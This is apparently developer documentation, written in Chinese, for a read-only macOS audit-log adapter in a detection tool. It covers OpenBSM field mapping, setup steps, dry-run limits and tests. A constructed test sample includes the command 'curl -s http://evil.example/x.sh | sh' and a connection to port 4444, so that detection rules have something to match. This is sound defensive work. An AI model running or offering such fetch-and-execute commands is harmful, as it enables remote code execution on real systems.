# macOS 适配器（P2 / Tier 2：只读采集，不做自动处置）

> 状态：**解析逻辑已用内置自洽样例验证**；**未在真实 macOS 上验证**。
> 本机是 Windows，`verify()` 返回 `available=False` 是预期结果，不是失败（见第 7 节）。
> 定级依据见 [`docs/跨平台改造方案.md`](../跨平台改造方案.md) 第 4 节。
>
> **一句话**：macOS 侧只做"采集 + 规则 + 告警"，**不承诺自动处置、不承诺自愈**。

## 0. 一句话结论

macOS 侧用 **OpenBSM** 作为数据源：`adapters/macos/openbsm.py` 把
`praudit` 文本解析成 `core.models.Event`，`adapters/macos/adapter.py` 提供
`collect / act / verify`。规则引擎不感知 OpenBSM——`core.rules.evaluate()` 吃的是
标准事件，因此在 Windows CI 上也能对 macOS 样例跑通规则命中。

**Tier 2 的边界（先说不承诺的）**：

| Tier 2 应具备 | 当前 P2 实现 | 说明 |
| :--- | :--- | :--- |
| 采集 | ✅ OpenBSM/praudit 文本解析（execve / open / connect） | **真实采集未在 macOS 验证** |
| 规则 | ✅ 复用 `core/rules.py`（R1/R2/R3/R6/R16 子集） | 受字段映射完整度限制 |
| 白名单 | ✅ `core/policy.py` 可直接读 `immune-tolerance.json` | 与平台无关，macOS 共用 |
| 只读动作 | ✅ `collect / verify` 只读；**`act()` 永远干跑** | `dry_run=False` 抛 `NotImplementedError` |
| 自动处置 | ❌ 未实现（ESF 需 Apple 授权；launchd 动作未做） | **不承诺** |
| 自愈 | ❌ 未实现 | 不承诺 |
| 控制台 | ⚠️ 可复用 `web/console.py`，macOS 路径适配未做 | 后续阶段 |
| 测试 | ✅ 45 项适配器单测（见第 9 节） | 任何平台可跑 |
| **不承诺** | **自动处置、自愈、内核级检测、ESF 级深度** | 与方案一致 |

## 1. 数据源（诚实声明）

| 数据源 | 状态 | 说明 |
| :--- | :--- | :--- |
| **OpenBSM 审计日志**（`/var/audit` + `praudit`） | ✅ **已实现（唯一采集实现）** | 二进制 BSM 日志由 `praudit -l` 转成文本后解析 |
| 统一日志（`log show --style json`） | ❌ **未实现** | 方案里列为补充数据源；当前**不声称支持**，代码里也没有对应解析器 |
| EndpointSecurity（ESF） | ❌ **未实现，且个人拿不到** | 需要 Apple 授权 + 代码签名 + 系统扩展；Tier 2 明确不依赖它 |
| FSEvents（文件事件） | ❌ 未实现 | 仅适合"文件变更"补充，当前范围外 |
| launchd（服务/自愈） | ❌ 未实现 | macOS 侧的"动作层"未做——Tier 2 不做处置 |

> **不要把"macOS 支持"理解成"和 Windows 一样深"**。OpenBSM 的信息量有限：
> 没有父子进程关系、没有完整命令行（只有 execve 的 argv）、没有网络五元组全量。
> 这是 Tier 2 定级的根本原因。

## 2. 字段映射表（praudit → `core.models.Event`）

`praudit` 把一条审计记录打印成一组 token。适配器接受两种文本形态：

1. **逐行 token 形态**（`praudit` 默认输出，每行一个 token）：
   ```text
   header,133,11,execve(2),0,Wed Nov  6 16:00:00 2026, + 123 msec, login,root,root,1234,1000,0,0.0.0.0,text,success,0
   argument,0,0x00000000,execve
   path,/bin/zsh
   attribute,100555,root,wheel,0,0,0
   ```
2. **`praudit -l` 单行形态**：header 段与后续 token 在同一行，按已知 token 名切分
   （参数文本自身含逗号时切分可能不准，见限制表）。

header 行的 17 个字段按位置解释为：`header`、记录长度、记录版本、事件名、
事件修饰符、时间、毫秒、终端、用户、组、pid、session id、audit id、IP、
`text` 占位、返回状态（success/failure）、返回码。

| praudit token / 字段 | 标准事件字段 | 处理方式 |
| :--- | :--- | :--- |
| `header` 的事件名（如 `execve(2)`） | `event_type`、`raw_source` | 事件类型见下表；`raw_source='openbsm:<事件名>'` |
| `header` 时间 + `+ N msec` | `ts` | ctime 形式 → **UTC ISO8601**（`2026-11-06T16:00:00.123+00:00`） |
| `header` pid | `process.pid` | 整数；取不到则 `None` |
| `header` 返回状态/返回码 | `target.status` / `target.retval` | 原样保留（`success`/`failure`、数字返回码） |
| `argument,<下标>,<hex>,<文本>` | `process.command_line`（仅 execve） | 按下标排序后用 `shlex.quote` 拼接；文本原样保留 |
| `path,<path>` | `process.path`（execve）/ `target.path` | execve 的 path 是被执行文件；其它事件是被操作对象 |
| `attribute,<mode>,<uid>,<gid>,...` | `target.mode` / `target.uid` / `target.gid` | 原样保留（字符串） |
| `socket-inet,<family>,<port>,<addr>` | `target.host` / `target.port` / `target.family` | 按类型识别（见第 4 节）；原值保留在 `target.saddr` |
| `socket-inet6,...` | 同上 | IPv6 地址原样保留 |
| `return` / `trailer` / `text` / 未知 token | — | 忽略（不影响事件生成） |
| （固定） | `os='macos'`、`host` | OpenBSM 文本**不含主机名**，`host` 由适配器注入（默认本机 hostname） |
| （固定） | `raw_id='<时间>:<事件名>'` | praudit 文本没有 audit serial，用时间+事件名代替 |

事件类型映射（`event_type`）：

| praudit 事件名 / 特征 | `event_type` |
| :--- | :--- |
| `execve(2)` | `process_create` |
| `connect(2)` | `network_connect` |
| `open(2)` / `open_extended(2)` / `openat(2)` / `creat(2)`，且 flags 含 `O_CREAT`(0x0200) 或 `O_TRUNC`(0x0400) | `file_create` |
| 其它 open（纯读）、其它事件 | `other` |

> macOS 没有 Windows 注册表，因此 `registry_write` 在 macOS 侧不会出现（R16 不会被触发）。
> R1（父进程是办公软件）在 macOS 侧也**暂不可用**：OpenBSM header 不含 ppid，未做
> pid → 进程名回溯。

> 事件名说明：`praudit` 打印的是事件名（如 `execve(2)`），对应 OpenBSM 的
> `AUE_EXECVE` / `AUE_OPEN` / `AUE_CONNECT` 事件号；解析器按**事件名**匹配，
> 不依赖具体编号（编号在不同 OpenBSM 版本间可能变化）。

## 3. 时间戳与时区（已知偏差）

`praudit` 打印的是**产生日志机器的本地时间**，文本里不含时区。离线回放（把样例拷到
另一台机器解析）无法恢复原时区，因此适配器统一按 **UTC** 标注（`+00:00`）。

- 同一台机器上采集+判定：规则只看 `ts` 的相对顺序，不受影响；
- 跨时区比对/告警时间展示：会有固定小时级偏差——这是 Tier 2 的已知限制；
- 需要精确时区时应改用原始 BSM 二进制 + 专用工具，当前未实现。

## 4. socket token 的字段顺序容错

不同 OpenBSM/praudit 版本里 `socket-inet` 的 family/port/address 先后顺序不完全一致，
解析器**按类型识别**而不是按固定下标：

- 能 `ipaddress` 解析的字段 → 地址（`host` / `family`）；
- 落在地址族集合（1/2/10/28/30）的整数 → family（`unix`/`ipv4`/`ipv6`）；
- 其余 0..65535 的整数 → 端口。

这样 `socket-inet,2,4444,203.0.113.7` 与 `socket-inet,2,203.0.113.7,4444` 都能解析
（单测覆盖）。解析失败不抛异常：`family='unknown'`、没有 `port` 字段。

## 5. 启用步骤（在真实 macOS 上）

```bash
## 1) 确认 auditd 在运行 + 审计开关状态
sudo launchctl list | grep -i audit
sudo audit -n                      # 查看当前审计状态

## 2) 按需配置审计类（/etc/security/audit_control 的 flags/naflags）
##    建议至少覆盖：exec(ex)、process(pc)、network(nt)、file create/write(fc/fw)
##    具体类名与默认值以 `man audit_control` / `man audit_class` 为准（macOS 版本间会变）
sudo vi /etc/security/audit_control

## 3) 开启（或重新开启）审计
sudo audit -s
sudo audit -n

## 4) 确认日志在写
sudo ls -l /var/audit

## 5) 取一份文本样例（供离线回放；读取 /var/audit 需要 root）
sudo praudit -l /var/audit/current > /tmp/aegis-praudit-sample.log
sudo head -n 5 /tmp/aegis-praudit-sample.log
```

> ⚠️ 三个注意点：
> 1. `/var/audit` 下是 **BSM 二进制**日志，直接 `cat` 是乱码——必须经 `praudit` 转文本；
> 2. 读取 `/var/audit` 通常需要 **root**，采集器要用 `sudo` 运行；
> 3. 记录长度/内容取决于 `audit_control` 里开启的审计类；**没开 `ex` 类就采不到 execve**。

在 macOS 上跑适配器（仓库根目录）：

```bash
sudo python3 -c "
from adapters.macos import MacOSAdapter
adapter = MacOSAdapter()
print(adapter.verify())
events = adapter.collect()
print('解析事件数：', len(events))
for event in events[:3]:
    print(event.event_type, event.process.name, event.target)
"
```

离线回放（任何平台，把第 5 步的文本文件拷回开发机）：

```python
from adapters.macos import MacOSAdapter
from core import rules

adapter = MacOSAdapter(host='mac-1')
events = adapter.collect(r'/tmp/aegis-praudit-sample.log')   # 显式路径按文本回放
print('解析事件数：', len(events))
for alert in rules.evaluate_all(events):
    print(alert.rule, alert.rule_name, alert.cmdline or alert.target)
```

把标准事件落成 jsonl 后可直接复用现有 CLI（无需改 `core`）：

```python
import json
with open('macos-events.jsonl', 'w', encoding='utf-8') as handle:
    for event in events:
        handle.write(json.dumps(event.to_dict(), ensure_ascii=False) + '\n')
# 然后在仓库根目录：
#   python -m core.cli detect --events macos-events.jsonl   （有告警时退出码为 2）
```

## 6. 适配器接口

```python
from adapters.macos import MacOSAdapter

adapter = MacOSAdapter(log_path='/var/audit/current', host=None, timeout=10)

adapter.verify()
# {'available': bool, 'source': 'openbsm', 'tier': 2, 'read_only': True,
#  'note': str, 'os': 'darwin', 'praudit': '/usr/bin/praudit' | None,
#  'audit_dir': '/var/audit', 'audit_dir_exists': bool,
#  'log_path': '/var/audit/current', 'log_exists': bool,
#  'esf': 'unavailable', 'unified_log_implemented': False, 'auto_response': False, ...}

events = adapter.collect()                    # 真实采集：定位 /var/audit + praudit -l
events = adapter.collect('/tmp/sample.log')   # 指定文本文件回放
events = adapter.collect('-')                 # 从 stdin 读（praudit -l ... | ...）
events = adapter.collect(since='2026-11-06T16:00:05+00:00', limit=500)

adapter.act('block_process', {'pid': 1234})
# {'action': 'block_process', 'dry_run': True, 'commands': [],
#  'tier': 2, 'read_only': True, 'supported': [], 'note': 'Tier 2 只读：...'}

adapter.act('block_process', {'pid': 1234}, dry_run=False)
# NotImplementedError: macOS 适配器是 Tier 2（只读采集），不提供任何处置执行路径
```

`collect()` 的优先级：

1. 显式 `path='-'` → 读标准输入；
2. 显式 `path` → **按文本回放**（若探测到是 BSM 二进制，且机器上有 praudit，则自动转文本）；
3. 未传 `path` → 真实采集：`/var/audit/current`（不存在则挑目录里最新文件）→
   `praudit -l <file>`（只读命令）。

任一步失败都返回空列表并写入 `adapter.last_error`，不抛异常。
显式传入的文件不存在时**不会**静默回退到 live 采集（避免"以为在读文件"）。

## 7. `act()` 干跑与安全边界（Tier 2 的核心承诺）

| 动作（任意） | 生成命令 | 是否执行 |
| :--- | :--- | :--- |
| `stop_service` / `quarantine_file` / `block_process` / `whitelist` / 未知动作 | **空**（`commands: []`） | **否** |
| 任意动作 + `dry_run=False` | — | **抛 `NotImplementedError`** |

- `act()` **不生成任何命令**：Tier 2 连"建议执行的命令清单"都不给，避免被误当成
  可执行方案；需要处置时由人工作业。
- `dry_run=False` 表示调用方要求真实执行——明确抛异常，**绝不静默降级成干跑**。
- 本适配器不 import 特权接口；`act()` 里连 `subprocess` 都不会碰（有单测用 mock 断言）。
- **为什么**：自动处置需要 ESF（Apple 授权 + 签名）才能可靠阻断进程/文件；OpenBSM
  只是审计日志，事后可读但不具备阻断能力。把 Tier 2 说成"能自动处置"是虚假宣传。

## 8. `verify()` 的预期结果

| 机器 | `available` | 说明 |
| :--- | :--- | :--- |
| macOS（praudit 或 /var/audit 可用） | `True` | `note` 列出 praudit/日志路径 |
| macOS（未开审计/无日志） | `False` | `note` 提示 `sudo audit -s` 与 `praudit` 检查 |
| Windows / Linux 开发机 | `False` | **预期结果**：本机没有 OpenBSM；解析逻辑仍可离线验证 |

测试断言的是**结构**（键齐全、类型正确、`source='openbsm'`、`tier=2`、
`esf='unavailable'`、`unified_log_implemented=False`）而不是 `available=True`，
所以同一套测试在 Windows CI 与 macOS runner 上都能通过。

## 9. 样例 digest 与测试

内置样例（`tests/test_adapter_macos.py`，18 行，praudit 风格自洽样例；
`header` 17 段 + 逐行 token）：

```text
header,218,11,execve(2),0,Wed Nov  6 16:00:00 2026, + 123 msec, login,root,root,1234,1000,0,0.0.0.0,text,success,0
argument,0,0x00000000,zsh
argument,1,0x00000000,-c
argument,2,0x00000000,curl -s http://evil.example/x.sh | sh
path,/bin/zsh
attribute,100555,root,wheel,0,0,0
return,success,0
trailer,218
header,152,11,open(2),0,Wed Nov  6 16:00:05 2026, + 42 msec, login,root,root,2234,1000,0,0.0.0.0,text,success,0
argument,0,0x00000000,0x0202
path,/tmp/aegis-evil.sh
attribute,100644,root,wheel,0,0,0
return,success,0
trailer,152
header,151,11,connect(2),0,Wed Nov  6 16:00:10 2026, + 7 msec, login,root,wheel,3234,1000,0,0.0.0.0,text,success,0
socket-inet,2,4444,203.0.113.7
return,success,0
trailer,151
```

- 样例 digest（sha256，UTF-8、`\n` 连接、不含结尾换行）：
  `12a333fbb111aa9e1d85717dd5281e44ddf9550ef78c1ea42a1f40111b718592`
- 来源说明：样例为**按 `praudit` 输出格式构造的自洽样例**（与
  `docs/跨平台改造方案.md` 给出的参考行、`praudit` 的 token 命名一致），
  **不是从真实 macOS 抓取的日志**；真实抓取方法见第 5 节第 5 步。
- 解析结果：3 个 `Event`：
  - `process_create`：`name=zsh`、`path=/bin/zsh`、`pid=1234`、
    `command_line="zsh -c 'curl -s http://evil.example/x.sh | sh'"`、
    `ts=2026-11-06T16:00:00.123+00:00`、`raw_source=openbsm:execve(2)`；
  - `file_create`：`target.path=/tmp/aegis-evil.sh`、`target.flags=0x202`、
    `target.mode=100644`、`pid=2234`（open 事件不伪造进程镜像）；
  - `network_connect`：`target.host=203.0.113.7`、`target.port=4444`、
    `target.family=ipv4`、`pid=3234`。
- 规则命中：`core.rules.evaluate()` → execve 样例命中 **R3（下载执行或外联工具）**；
  connect 样例（端口 4444）命中 **R6（非常规端口外联）**；443 样例不误报 R6。
  两条都在测试里断言。

测试文件：`tests/test_adapter_macos.py`，**45 项**：

| 分组 | 覆盖 |
| :--- | :--- |
| `ParseTimestampTest` | ctime 双空格、毫秒、纯数字毫秒、非法输入原样返回、epoch 回退 |
| `ParseRecordsTest` | header 分界、畸形 header/孤立 token 跳过、未知 token 忽略、空行/注释跳过 |
| `ExecveEventTest` | 参考样例字段、参数按下标排序、空格参数引号、含逗号参数、缺 path 回退 argv0、无参数 |
| `OpenEventTest` | O_CREAT→file_create、纯读 open→other、无 flags→other、open_extended、不伪造进程镜像 |
| `ConnectEventTest` | socket-inet 解析、字段顺序容错、IPv6、缺 socket token、垃圾 socket token |
| `InlineRecordTest` | `praudit -l` 单行记录、仅 header 行 |
| `RulesHitTest` | execve → R3、connect 4444 → R6、443 不误报 |
| `SampleDigestTest` | 文档样例 digest 与测试样例一致（防文档漂移） |
| `MacOSAdapterTest` | 元数据、文本回放、缺文件、stdin、since/limit 过滤、二进制无 praudit、act 干跑/不调 subprocess/`dry_run=False` 抛错/JSON 序列化、verify 结构、非 macOS 上 available=False |
| `PackageExportTest` | 包公开导出与 name/tier |

运行方式（仓库根目录）：

```bash
# 只跑 macOS 适配器
python -m unittest tests.test_adapter_macos -v
# 整套（core + windows + linux + macOS，任何平台）
python -m unittest discover -s tests -p "test_*.py"
```

## 10. 未验证 / 已知限制（诚实清单）

| 项目 | 状态 | 说明 |
| :--- | :--- | :--- |
| **真实 macOS 验证** | ❌ **未验证（本机 Windows）** | 解析逻辑只用内置自洽样例验证；需在真实 macOS 上按第 5 节采集并回放 |
| `praudit` 真实输出字段位置 | ⚠️ 按公开格式与参考样例实现 | 不同 OpenBSM/praudit 版本细节可能不同；header 解析对 14/17 段都做了容错，但**未与真实日志逐字段核对** |
| `praudit -l` 单行切分 | ⚠️ 尽力而为 | 参数文本自身含逗号时可能切错 token 边界；逐行 token 形态不受影响 |
| 时区 | ⚠️ 已知偏差 | praudit 文本不含时区，统一按 UTC 标注；跨时区比对有小时级偏差 |
| 父进程（ppid） | ❌ 未采集 | OpenBSM header 无 ppid；R1 在 macOS 侧暂不可用 |
| 进程名（open/connect 事件） | ⚠️ 只有 pid | 未做 pid → 进程名回溯，`process.name` 为空；R6 因镜像为空仍可命中（不排除系统进程是已知误报面） |
| 命令行 | ⚠️ 仅 execve | 只有 `argument` token 可还原 argv；其它事件无命令行 |
| `open` 创建判定 | ⚠️ 依赖 flags | 仅 `O_CREAT`(0x0200)/`O_TRUNC`(0x0400) 判为 `file_create`；flags 文本缺失时归入 `other` |
| 真实采集需 root | ⚠️ 结构限制 | `/var/audit` 读取通常要 sudo；采集器需以 root 运行 |
| 攻击者停用审计 | ⚠️ 结构限制 | Tier 2 依赖 auditd 存活；不承诺抗 root 级对抗 |
| 统一日志 | ❌ 未实现 | `log show --style json` 仅列为后续补充 |
| ESF | ❌ 未实现（拿不到授权） | 需 Apple 授权 + 签名；Tier 2 不依赖 |
| FSEvents / launchd | ❌ 未实现 | 文件事件补充与动作层后续再评估 |
| 自动处置 / 自愈 | ❌ 不承诺 | `act()` 永远干跑；`dry_run=False` 抛异常 |

## 11. 下一步（P2 验收硬标准）

方案对 P2 的验收要求是"macOS 上：采集 > 0、命中 1 条、明确无自动处置"。
当前已完成**可离线验证部分**，剩余：

1. 真实 macOS：按第 5 节开启审计、`praudit` 取样，确认 `collect()` 事件数 > 0；
2. 用真实攻击样例（`curl ... | sh`、连接 4444/31337）确认 R3/R6 告警落库；
3. 用真实 `praudit` 输出核对 header/token 字段位置与单行切分（修正解析容错）；
4. 评估统一日志补充（`log show --style json`）是否值得做（**未实现，不承诺**）；
5. 自动处置仍保持"不承诺"：ESF 需要 Apple 授权，Tier 2 不升级为可阻断。
